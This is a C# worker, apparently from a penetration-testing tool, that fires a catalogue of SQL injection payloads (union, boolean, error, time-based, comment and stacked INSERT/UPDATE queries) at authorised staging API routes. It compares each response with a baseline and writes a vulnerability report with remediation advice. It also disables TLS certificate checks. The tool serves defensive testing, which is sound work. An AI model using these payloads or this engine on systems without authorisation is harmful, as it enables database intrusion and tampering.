using System.Collections.Concurrent;
using System.Diagnostics;
using System.Net.Http.Headers;
using System.Text;
using System.Text.RegularExpressions;
using RadTestSecurity.Api.Models;
using RadTestSecurity.Api.Repositories;
using RadTestSecurity.Api.Services;
using RadTestSecurity.Api.Sqli;

namespace RadTestSecurity.Api.Workers;

/// <summary>
/// Worker que executa provas controladas de SQL Injection contra rotas autorizadas.
/// Envia payloads reais (SELECT e opcionalmente INSERT) e analisa as respostas
/// para detectar vulnerabilidades, gerando evidências concretas para o relatório.
/// ⚠️ USO EXCLUSIVO EM HOMOLOGAÇÃO / REDE FECHADA ⚠️
/// </summary>
public class SqliLabWorker(
    IServiceScopeFactory aScopeFactory,
    ILogger<SqliLabWorker> aLogger) : BackgroundService
{
    private readonly ConcurrentQueue<int> _fila = new();

    public void Enqueue(int aRunId) => _fila.Enqueue(aRunId);

    protected override async Task ExecuteAsync(CancellationToken aStoppingToken)
    {
        while (!aStoppingToken.IsCancellationRequested)
        {
            if (_fila.TryDequeue(out var runId))
                await ProcessarAsync(runId, aStoppingToken);
            else
                await Task.Delay(400, aStoppingToken);
        }
    }

    // ============================================================
    // CATÁLOGO DE PAYLOADS
    // ============================================================

    /// <param name="Falso">Par da prova booleana: mesma injeção com a condição falsa.</param>
    private record PayloadEntry(string Categoria, string Payload, string Descricao, string Impacto,
        bool SoInsert = false, string? Falso = null);

    private const int AtrasoMs = 3000;

    private static readonly List<PayloadEntry> Catalogo =
    [
        // ─── Union-Based (prova: erro de contagem de colunas ou versão do SGBD na resposta) ──
        new("UnionBased",  "' UNION SELECT NULL--",               "Union com 1 coluna NULL",                "Critical"),
        new("UnionBased",  "' UNION SELECT NULL,NULL--",          "Union com 2 colunas NULL",               "Critical"),
        new("UnionBased",  "' UNION SELECT NULL,NULL,NULL--",     "Union com 3 colunas NULL",               "Critical"),
        new("UnionBased",  "' UNION SELECT 1,@@version,3--",      "Union extraindo versão do SGBD",         "Critical"),
        new("UnionBased",  "1 UNION SELECT 1,@@version,3--",      "Union numérico extraindo versão",        "Critical"),

        // ─── Boolean-Based Blind (prova: verdadeiro ≠ falso, verdadeiro estável) ─────
        new("BooleanBased", "' OR 1=1--",         "Bypass clássico: sempre verdadeiro",   "High",     Falso: "' OR 1=2--"),
        new("BooleanBased", "' OR '1'='1",        "Bypass com aspas balanceadas",         "High",     Falso: "' OR '1'='2"),
        new("BooleanBased", "1' AND '1'='1",      "Condição verdadeira x falsa (texto)",  "High",     Falso: "1' AND '1'='2"),
        new("BooleanBased", "1 AND 1=1",          "Condição verdadeira x falsa (número)", "High",     Falso: "1 AND 1=2"),
        new("BooleanBased", "\" OR 1=1--",        "Bypass com aspas duplas",              "High",     Falso: "\" OR 1=2--"),
        new("BooleanBased", "admin' OR '1'='1",   "Bypass de login clássico",             "Critical", Falso: "admin' OR '1'='2"),

        // ─── Error-Based (prova: mensagem do banco que não existe na referência) ─────
        new("ErrorBased",  "'",                                   "Aspa solta quebra a query",              "High"),
        new("ErrorBased",  "' AND CONVERT(int,@@version)=1--",    "Extração via erro de CONVERT",           "High"),
        new("ErrorBased",  "' AND 1=CAST(@@version AS int)--",    "Extração via erro de CAST",              "High"),
        new("ErrorBased",  "'; SELECT * FROM tabela_inexistente--","Erro de tabela inexistente",             "Medium"),
        new("ErrorBased",  "1/0",                                 "Divisão por zero em contexto numérico",  "High"),
        new("ErrorBased",  "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))-- -", "EXTRACTVALUE (MySQL)", "High"),

        // ─── Time-Based Blind (prova: duas tentativas ~3s mais lentas que a referência) ──
        new("TimeBased",   "1'; WAITFOR DELAY '0:0:3'--",         "Delay 3s via WAITFOR (SQL Server, texto)", "High"),
        new("TimeBased",   "1; WAITFOR DELAY '0:0:3'--",          "Delay 3s via WAITFOR (SQL Server, número)","High"),
        new("TimeBased",   "1' AND (SELECT 1 FROM (SELECT(SLEEP(3)))x)-- -", "Delay 3s via SLEEP (MySQL)", "High"),
        new("TimeBased",   "1'; SELECT pg_sleep(3)--",            "Delay 3s via pg_sleep (PostgreSQL)",     "High"),

        // ─── Comment Injection ─────────────────────────────────
        new("CommentInjection", "admin'--",                       "Comentário para ignorar senha",          "Critical"),
        new("CommentInjection", "admin'/*",                       "Comentário bloco para truncar query",    "High"),
        new("CommentInjection", "1/**/OR/**/1=1",                 "Bypass com comentários inline",          "High", Falso: "1/**/AND/**/1=2"),
        new("CommentInjection", "' OR ''='",                      "String vazia como escape",               "Medium", Falso: "' AND 'a'='b"),

        // ─── Stacked Queries (INSERT mode) ─────────────────────
        new("StackedQuery", "'; INSERT INTO AuditLog(Acao,OcorreuEm) VALUES('SQLI_PROVA',GETUTCDATE())--",
            "Stacked insert em tabela de auditoria",               "Critical", true),
        new("StackedQuery", "'; UPDATE Configuracao SET Valor='SQLI_PROVA' WHERE Chave='_sqli_test_marker'--",
            "Stacked update em configuração",                      "Critical", true),
        new("StackedQuery", "'; SELECT 1; INSERT INTO AuditLog(Acao,OcorreuEm) VALUES('SQLI_CHAIN',GETUTCDATE())--",
            "Query encadeada: select + insert",                    "Critical", true),
    ];

    // ============================================================
    // PROCESSAMENTO
    // ============================================================

    private async Task ProcessarAsync(int aRunId, CancellationToken aCt)
    {
        using var scope = aScopeFactory.CreateScope();
        var runRepo = scope.ServiceProvider.GetRequiredService<IRunRepository>();
        var alvoRepo = scope.ServiceProvider.GetRequiredService<IAlvoRepository>();

        try
        {
            var run = await runRepo.BuscarSqliLabAsync(aRunId);
            if (run == null) return;

            var alvo = await alvoRepo.BuscarPorIdAsync(run.AlvoId);
            if (alvo == null) return;

            // Trava de segurança extra: nunca rodar em Cliente
            if (alvo.Ambiente == "Cliente")
            {
                run.Status = "Erro";
                run.ResumoNarrativa = "⛔ Execução bloqueada: alvo em ambiente Cliente.";
                await runRepo.ConcluirSqliLabAsync(run);
                return;
            }

            await runRepo.AtualizarProgressoSqliLabAsync(aRunId, 5, "Rodando");

            using var handler = new HttpClientHandler
            {
                ServerCertificateCustomValidationCallback = (_, _, _, _) => true
            };
            ProxySaida.AplicarEm(handler);
            using var http = new HttpClient(handler) { Timeout = TimeSpan.FromSeconds(10) };
            http.DefaultRequestHeaders.UserAgent.ParseAdd("RadTestSecurity-SqliLab/1.1");
            http.DefaultRequestHeaders.Add("X-RadTestSecurity", "sqli-lab-prova-controlada");

            // Login no alvo (credencial de laboratório), se houver
            Services.SessaoAlvo? sessao = null;
            if (!string.IsNullOrWhiteSpace(alvo.CredencialLabUsuario) &&
                !string.IsNullOrWhiteSpace(alvo.CredencialLabSenhaHash))
            {
                var protector = scope.ServiceProvider.GetRequiredService<Services.CredencialLabProtector>();
                var senha = protector.Revelar(alvo.CredencialLabSenhaHash);
                if (senha != null)
                    sessao = await Services.LoginAlvo.EntrarAsync(http, alvo, alvo.CredencialLabUsuario!, senha, aLogger, aCt);
            }
            string? bearerToken = sessao?.Cabecalho == "Authorization" && sessao.Valor.StartsWith("Bearer ")
                ? sessao.Valor["Bearer ".Length..] : null;

            var urlBase = alvo.BaseRotas;
            // Nunca DELETE: até o valor de referência ("1") apagaria um registro real do alvo
            var rotas = alvo.Rotas.Where(r => r.PermiteAtaque && r.Metodo != "DELETE").ToList();

            // Contrato OpenAPI → parâmetros de query e campos do corpo reais de cada rota
            var exemplos = new Dictionary<string, Services.ExemploRequisicao>();
            var contrato = await Services.ContratoOpenApi.BaixarAsync(http, alvo, sessao, aCt);
            if (contrato != null) exemplos = Services.ExemplosOpenApi.Montar(contrato);

            // IDs reais, para os {id} do caminho caírem em registros que existem (e a injeção chegar ao SELECT)
            var idsReais = await ColetarIdsReaisAsync(http, urlBase, rotas, bearerToken, aCt);

            // Cada rota vira um ou mais pontos de injeção (um {id}, um parâmetro de query, um campo do corpo)
            var alvosInjecao = rotas
                .SelectMany(r => Sqli.InjecaoRotas.Pontos(
                    urlBase, r, exemplos.GetValueOrDefault(Services.ExemplosOpenApi.Chave(r.Metodo, r.Caminho)), idsReais))
                .ToList();

            // Filtrar payloads pelo modo
            var payloads = run.Modo == "Insert"
                ? Catalogo.ToList()
                : Catalogo.Where(p => !p.SoInsert).ToList();

            var resultados = new List<ResultadoSqliLab>();
            var totalTentativas = alvosInjecao.Count * payloads.Count;
            var tentativaAtual = 0;

            aLogger.LogInformation(
                "SQLi Lab #{RunId}: {Total} provas ({Pontos} pontos de {Rotas} rotas × {Payloads} payloads) modo {Modo}, contrato={Contrato}, login={Login}",
                aRunId, totalTentativas, alvosInjecao.Count, rotas.Count, payloads.Count, run.Modo, contrato != null, bearerToken != null);

            foreach (var alvoInj in alvosInjecao)
            {
                // Referência: o mesmo pedido com valor válido, duas vezes (estabilidade e tempo normal)
                var referencia = await ObterReferenciaAsync(http, alvoInj, bearerToken, aCt);

                foreach (var payload in payloads)
                {
                    aCt.ThrowIfCancellationRequested();

                    var resultado = referencia == null
                        ? SemReferencia(alvoInj, payload)
                        : await TestarPayloadAsync(http, alvoInj, payload, referencia, bearerToken, aCt);
                    resultados.Add(resultado);
                    resultado.RunSqliLabId = aRunId;

                    await runRepo.SalvarResultadoSqliLabAsync(resultado);

                    tentativaAtual++;
                    var pct = 5 + (int)(90.0 * tentativaAtual / Math.Max(totalTentativas, 1));
                    await runRepo.AtualizarProgressoSqliLabAsync(aRunId, Math.Min(pct, 95), "Rodando");
                }
            }

            // Consolidar resultados
            run.TotalTentativas = resultados.Count;
            run.Vulneraveis = resultados.Count(r => r.Conseguiu);
            // Só é "seguro" o que chegou à aplicação e foi testado. 401/429/404 e a página do front = não testado.
            run.Erros = resultados.Count(NaoTestou);
            run.Seguros = resultados.Count(r => !r.Conseguiu && !NaoTestou(r));
            run.Status = "Concluido";
            run.ResumoNarrativa = GerarResumo(run, resultados, alvo, bearerToken != null);

            await runRepo.ConcluirSqliLabAsync(run);

            aLogger.LogInformation(
                "SQLi Lab #{RunId} concluído: {Vuln} vulneráveis, {Seg} seguros, {Err} erros",
                aRunId, run.Vulneraveis, run.Seguros, run.Erros);
        }
        catch (OperationCanceledException)
        {
            await runRepo.AtualizarProgressoSqliLabAsync(aRunId, 0, "Cancelado");
        }
        catch (Exception ex)
        {
            aLogger.LogError(ex, "Erro no SQLi Lab #{RunId}", aRunId);
            try
            {
                var runErro = await runRepo.BuscarSqliLabAsync(aRunId);
                if (runErro != null)
                {
                    runErro.Status = "Erro";
                    runErro.ResumoNarrativa = $"Erro inesperado: {ex.GetBaseException().Message}";
                    await runRepo.ConcluirSqliLabAsync(runErro);
                }
            }
            catch { /* melhor esforço */ }
        }
    }

    private record Referencia(RespostaHttp Resposta, int TempoMs);

    private static async Task<Referencia?> ObterReferenciaAsync(
        HttpClient aHttp, AlvoInjecao aAlvo, string? aToken, CancellationToken aCt)
    {
        var a = await EnviarAsync(aHttp, aAlvo, aAlvo.ValorBaseline, aToken, aCt);
        var b = await EnviarAsync(aHttp, aAlvo, aAlvo.ValorBaseline, aToken, aCt);
        if (a == null || b == null) return null;
        return new Referencia(a, Math.Max(a.TempoMs, b.TempoMs));
    }

    private static ResultadoSqliLab SemReferencia(AlvoInjecao aAlvo, PayloadEntry aPayload) => new()
    {
        Categoria = aPayload.Categoria,
        Metodo = aAlvo.Rota.Metodo,
        Rota = aAlvo.Rota.Caminho,
        Payload = aPayload.Payload,
        Impacto = aPayload.Impacto,
        Parametro = aAlvo.Descricao,
        Detalhe = "Rota não respondeu ao pedido de referência (valor válido) — sem base de comparação, prova não executada."
    };

    // ============================================================
    // TESTAR UM PAYLOAD EM UMA ROTA
    // ============================================================

    private static async Task<ResultadoSqliLab> TestarPayloadAsync(
        HttpClient aHttp, AlvoInjecao aAlvo, PayloadEntry aPayload,
        Referencia aRef, string? aToken, CancellationToken aCt)
    {
        var resultado = new ResultadoSqliLab
        {
            Categoria = aPayload.Categoria,
            Metodo = aAlvo.Rota.Metodo,
            Rota = aAlvo.Rota.Caminho,
            Payload = aPayload.Falso == null ? aPayload.Payload : $"{aPayload.Payload}  ⟷  {aPayload.Falso}",
            Impacto = aPayload.Impacto,
            Parametro = aAlvo.Descricao
        };

        try
        {
            var resp = await EnviarAsync(aHttp, aAlvo, aPayload.Payload, aToken, aCt, aToleraTimeout: true);
            if (resp == null)
            {
                resultado.Detalhe = "Erro na requisição (sem resposta).";
                return resultado;
            }

            resultado.StatusHttp = resp.Status == 0 ? null : resp.Status;
            resultado.TempoRespostaMs = resp.TempoMs;
            resultado.Evidencia = TruncarEvidencia(resp.Corpo);

            var sinais = new List<string>();
            var refCorpo = aRef.Resposta.Corpo;

            // 1. Erro de banco que só aparece com o payload
            var erro = SqliAnalise.ErroSqlNovo(resp.Corpo, refCorpo, aPayload.Payload);
            if (erro != null)
                sinais.Add($"Mensagem de erro do banco ausente na referência: '{erro}'");

            // 2. UNION trouxe a versão do SGBD
            if (aPayload.Categoria == "UnionBased")
            {
                var versao = SqliAnalise.VersaoSgbdNova(resp.Corpo, refCorpo, aPayload.Payload);
                if (versao != null) sinais.Add($"Resposta trouxe a versão do SGBD: '{versao}'");
            }

            // 3. Atraso confirmado duas vezes
            if (aPayload.Categoria == "TimeBased" && resp.TempoMs >= aRef.TempoMs + AtrasoMs * 0.8)
            {
                var repete = await EnviarAsync(aHttp, aAlvo, aPayload.Payload, aToken, aCt, aToleraTimeout: true);
                if (repete != null && SqliAnalise.AtrasoConfirmado(aRef.TempoMs, resp.TempoMs, repete.TempoMs, AtrasoMs))
                    sinais.Add($"Atraso confirmado 2x: {resp.TempoMs}ms e {repete.TempoMs}ms (referência {aRef.TempoMs}ms)");
            }

            // 4. Prova booleana diferencial
            if (aPayload.Falso != null && resp.Status != 0)
            {
                var verdadeiro2 = await EnviarAsync(aHttp, aAlvo, aPayload.Payload, aToken, aCt);
                var falso = await EnviarAsync(aHttp, aAlvo, aPayload.Falso, aToken, aCt);
                if (verdadeiro2 != null && falso != null &&
                    SqliAnalise.DiferencaBooleana(resp, verdadeiro2, falso, aPayload.Payload, aPayload.Falso))
                {
                    sinais.Add("Condição verdadeira e falsa respondem diferente " +
                               $"(V: HTTP {resp.Status}, {resp.Corpo.Length} bytes | F: HTTP {falso.Status}, {falso.Corpo.Length} bytes) " +
                               "— o banco está avaliando o texto enviado");
                }
            }

            resultado.Conseguiu = sinais.Count > 0;
            if (resultado.Conseguiu)
            {
                resultado.Detalhe = $"🔴 VULNERÁVEL — {string.Join(" | ", sinais)}";
                resultado.Recomendacao = GerarRecomendacao(aPayload.Categoria);
            }
            else
            {
                resultado.Detalhe = resp.Status == 0
                    ? "Timeout na requisição, sem confirmação na repetição."
                    : EhPaginaFront(resp.Corpo, resp.Status)
                        ? "🟡 Caiu na página do front (SPA), a rota não casou no servidor — payload não testado."
                        : DescreverSeguro(resp.Status, aRef.Resposta.Status);
            }
        }
        catch (OperationCanceledException) when (aCt.IsCancellationRequested)
        {
            throw;
        }
        catch (Exception ex)
        {
            resultado.Detalhe = $"Erro na requisição: {ex.GetBaseException().Message}";
        }

        return resultado;
    }

    /// Envia o valor no ponto de injeção da rota. Timeout vira Status 0 se aToleraTimeout; senão null.
    private static async Task<RespostaHttp?> EnviarAsync(
        HttpClient aHttp, AlvoInjecao aAlvo, string aValor, string? aToken,
        CancellationToken aCt, bool aToleraTimeout = false)
    {
        using var request = aAlvo.Construir(aValor);
        if (!string.IsNullOrWhiteSpace(aToken))
            request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", aToken);

        var sw = Stopwatch.StartNew();
        try
        {
            using var response = await aHttp.SendAsync(request, aCt);
            var corpo = "";
            try { corpo = await response.Content.ReadAsStringAsync(aCt); } catch { /* corpo vazio */ }
            return new RespostaHttp((int)response.StatusCode, corpo, (int)sw.ElapsedMilliseconds);
        }
        catch (TaskCanceledException) when (!aCt.IsCancellationRequested)
        {
            return aToleraTimeout ? new RespostaHttp(0, "", (int)sw.ElapsedMilliseconds) : null;
        }
        catch (HttpRequestException)
        {
            return null;
        }
    }

    /// <summary>Resposta 200 que na verdade é o index.html do front (SPA): a rota não casou no servidor.</summary>
    private static bool EhPaginaFront(string? aCorpo, int? aStatus)
    {
        if (aStatus is not 200 || string.IsNullOrEmpty(aCorpo)) return false;
        var t = aCorpo.TrimStart();
        return t.StartsWith("<!DOCTYPE", StringComparison.OrdinalIgnoreCase) || t.StartsWith("<html", StringComparison.OrdinalIgnoreCase);
    }

    /// <summary>Não é "seguro": a tentativa não chegou a uma consulta (login, limite, rota não casou, sem resposta).</summary>
    private static bool NaoTestou(ResultadoSqliLab aR) =>
        !aR.Conseguiu && (aR.StatusHttp is null or 401 or 404 or 429 || EhPaginaFront(aR.Evidencia, aR.StatusHttp));

    /// <summary>Visita rotas de listagem (GET sem {id}) e colhe IDs reais, para os {id} do caminho existirem.</summary>
    private static async Task<List<string>> ColetarIdsReaisAsync(
        HttpClient aHttp, string aUrlBase, List<AlvoRota> aRotas, string? aToken, CancellationToken aCt)
    {
        var ids = new List<string>();
        var listagens = aRotas
            .Where(r => r.Metodo == "GET" && !r.Caminho.Contains('{'))
            .Take(15);
        foreach (var rota in listagens)
        {
            if (ids.Count >= 10) break;
            try
            {
                using var req = new HttpRequestMessage(HttpMethod.Get, aUrlBase + rota.Caminho);
                if (!string.IsNullOrWhiteSpace(aToken)) req.Headers.Authorization = new AuthenticationHeaderValue("Bearer", aToken);
                using var resp = await aHttp.SendAsync(req, aCt);
                if (!resp.IsSuccessStatusCode) continue;
                var corpo = await resp.Content.ReadAsStringAsync(aCt);
                if (corpo.Length > 500_000 || EhPaginaFront(corpo, 200)) continue;
                System.Text.Json.Nodes.JsonNode? no = null;
                try { no = System.Text.Json.Nodes.JsonNode.Parse(corpo); } catch (System.Text.Json.JsonException) { }
                ColherIds(no, ids);
            }
            catch (Exception ex) when (ex is HttpRequestException or TaskCanceledException) { }
        }
        return ids;
    }

    private static readonly Regex NomeDeId = new(@"(^|[._])id$|guid$|codigo$|^id", RegexOptions.IgnoreCase | RegexOptions.Compiled);

    private static void ColherIds(System.Text.Json.Nodes.JsonNode? aNo, List<string> aIds)
    {
        if (aIds.Count >= 10 || aNo == null) return;
        switch (aNo)
        {
            case System.Text.Json.Nodes.JsonArray arr:
                foreach (var item in arr.Take(5)) ColherIds(item, aIds);
                break;
            case System.Text.Json.Nodes.JsonObject obj:
                foreach (var (nome, valor) in obj)
                {
                    if (valor is System.Text.Json.Nodes.JsonValue v && NomeDeId.IsMatch(nome))
                    {
                        var k = v.GetValueKind();
                        if (k is System.Text.Json.JsonValueKind.Number or System.Text.Json.JsonValueKind.String)
                        {
                            var s = v.ToString();
                            if (s.Length is > 0 and <= 40 && !aIds.Contains(s)) aIds.Add(s);
                        }
                    }
                    else if (valor is System.Text.Json.Nodes.JsonObject or System.Text.Json.Nodes.JsonArray)
                        ColherIds(valor, aIds);
                }
                break;
        }
    }

    private static string DescreverSeguro(int aStatus, int aStatusReferencia)
    {
        if (aStatus >= 500 && aStatusReferencia < 500)
            return $"🟡 HTTP {aStatus} só com o payload (referência {aStatusReferencia}), sem mensagem de banco — " +
                   "não prova injeção, mas a entrada não está sendo validada. Investigar o log da API.";
        return aStatus switch
        {
            200 => "🟢 Resposta equivalente à referência — sem sinal de injeção.",
            400 => "🟢 Servidor rejeitou payload com Bad Request (validação ativa).",
            401 => "🟡 Não autorizado — payload não chegou à camada de dados.",
            429 => "🟡 Limite de requisições (rate limit) — payload não chegou à camada de dados.",
            403 => "🟢 Forbidden — WAF ou middleware bloqueou a requisição.",
            404 => "🟡 Rota não encontrada.",
            422 => "🟢 Validação de input rejeitou o payload.",
            _ => $"🟡 HTTP {aStatus} — payload não causou diferença comprovável."
        };
    }

    // ============================================================
    // HELPERS
    // ============================================================

    private static string GerarRecomendacao(string aCategoria) => aCategoria switch
    {
        "UnionBased" =>
            "Use consultas parametrizadas (PreparedStatement / Dapper com @param). " +
            "Nunca concatene strings para montar SQL. Implemente WAF e validação de input.",
        "BooleanBased" =>
            "Valide e sanitize todos os inputs no backend. " +
            "Use ORM ou queries parametrizadas. Retorne mensagens de erro genéricas.",
        "ErrorBased" =>
            "Desabilite mensagens de erro detalhadas em produção (ASPNETCORE_ENVIRONMENT=Production). " +
            "Nunca exponha stack traces ao cliente. Use middleware de tratamento global de erros.",
        "TimeBased" =>
            "Use queries parametrizadas para evitar injeção de WAITFOR/SLEEP. " +
            "Implemente timeout no banco e monitore queries lentas.",
        "StackedQuery" =>
            "CRÍTICO: Stacked queries permitidas indicam ausência total de parametrização. " +
            "Migre IMEDIATAMENTE para consultas parametrizadas. Restrinja permissões do usuário SQL.",
        "CommentInjection" =>
            "Valide formato dos inputs (e.g., email deve ser email, ID deve ser numérico). " +
            "Use queries parametrizadas e whitelist de caracteres permitidos.",
        _ => "Use consultas parametrizadas e valide todos os inputs."
    };

    private static string GerarResumo(RunSqliLab aRun, List<ResultadoSqliLab> aResultados, Alvo aAlvo, bool aLogou)
    {
        var sb = new StringBuilder();
        sb.AppendLine($"## SQL Injection Lab — Relatório");
        sb.AppendLine($"**Alvo:** {aAlvo.Nome} ({aAlvo.Ambiente})");
        sb.AppendLine($"**Modo:** {aRun.Modo} | **URL:** {aAlvo.BaseRotas}");
        sb.AppendLine();

        var vulneraveis = aResultados.Where(r => r.Conseguiu).ToList();
        var naoChegaram = aResultados.Count(NaoTestou);
        if (vulneraveis.Count == 0 && naoChegaram == aResultados.Count)
        {
            sb.AppendLine("⚠️ **Nada foi testado:** nenhuma tentativa chegou à aplicação (404 ou sem resposta).");
            sb.AppendLine($"Confira a URL do alvo e as rotas: os payloads foram para {aAlvo.BaseRotas} + rota.");
        }
        else if (vulneraveis.Count == 0)
        {
            if (naoChegaram > 0)
            {
                sb.AppendLine($"⚠️ {naoChegaram} de {aResultados.Count} tentativa(s) não foram testadas de fato (login exigido, limite de requisições, rota não casou ou sem resposta).");
                var exigemLogin = aResultados.Count(r => r.StatusHttp == 401);
                if (!aLogou && exigemLogin > 0)
                    sb.AppendLine($"➡️ {exigemLogin} pararam no login (HTTP 401). Cadastre a credencial do Lab no alvo (em Alvos) para testar as rotas autenticadas.");
            }
            sb.AppendLine("✅ **Nenhuma vulnerabilidade de SQL Injection detectada nas tentativas que chegaram à aplicação.**");
            sb.AppendLine("Lembre: só conta como seguro o que foi efetivamente testado.");
        }
        else
        {
            sb.AppendLine($"🔴 **{vulneraveis.Count} vulnerabilidade(s) detectada(s) de {aResultados.Count} tentativas.**");
            sb.AppendLine();

            var porCategoria = vulneraveis.GroupBy(r => r.Categoria);
            foreach (var grupo in porCategoria)
            {
                sb.AppendLine($"### {grupo.Key} ({grupo.Count()})");
                foreach (var r in grupo.Take(5))
                {
                    sb.AppendLine($"- `{r.Metodo} {r.Rota}` → `{r.Payload}` [{r.Impacto}]");
                }
                if (grupo.Count() > 5)
                    sb.AppendLine($"  ... e mais {grupo.Count() - 5} ocorrência(s).");
                sb.AppendLine();
            }

            sb.AppendLine("### Recomendações Prioritárias");
            sb.AppendLine("1. Migrar TODAS as queries para consultas parametrizadas (Dapper @param, EF Core LINQ).");
            sb.AppendLine("2. Desabilitar mensagens de erro detalhadas em ambientes não-dev.");
            sb.AppendLine("3. Implementar validação de input no backend (whitelist, tipos esperados).");
            sb.AppendLine("4. Aplicar princípio de menor privilégio no usuário SQL.");
        }

        return sb.ToString();
    }

    private static string TruncarEvidencia(string aBody)
    {
        if (string.IsNullOrEmpty(aBody)) return "(vazio)";
        return aBody.Length > 2000 ? aBody[..2000] + "... (truncado)" : aBody;
    }
}
